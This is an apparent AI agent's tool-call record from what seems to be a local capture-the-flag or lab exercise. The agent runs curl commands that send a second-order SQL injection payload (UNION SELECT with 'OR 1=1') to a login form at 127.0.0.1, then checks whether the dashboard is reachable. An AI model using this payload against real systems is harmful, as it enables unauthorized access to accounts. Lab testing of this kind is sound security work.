# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"rm -f /tmp/cj; echo '=== login ==='; curl -s -c /tmp/cj -b /tmp/cj --data-urlencode \"username=x' UNION SELECT \\\"admin' OR 1=1 -- -\\\" -- -\" --data-urlencode 'password=whatever123' --data-urlencode 'submit=submit' http://127.0.0.1:32938/index.php; echo; echo '=== dashboard ==='; curl -s -b /tmp/cj -o /tmp/dash.html -w 'code=%{http_code}\\n' http://127.0.0.1:32938/dashboard.php; head -c 500 /tmp/dash.html","timeout":30},"identifier":"login_second_order_bypass"}
```

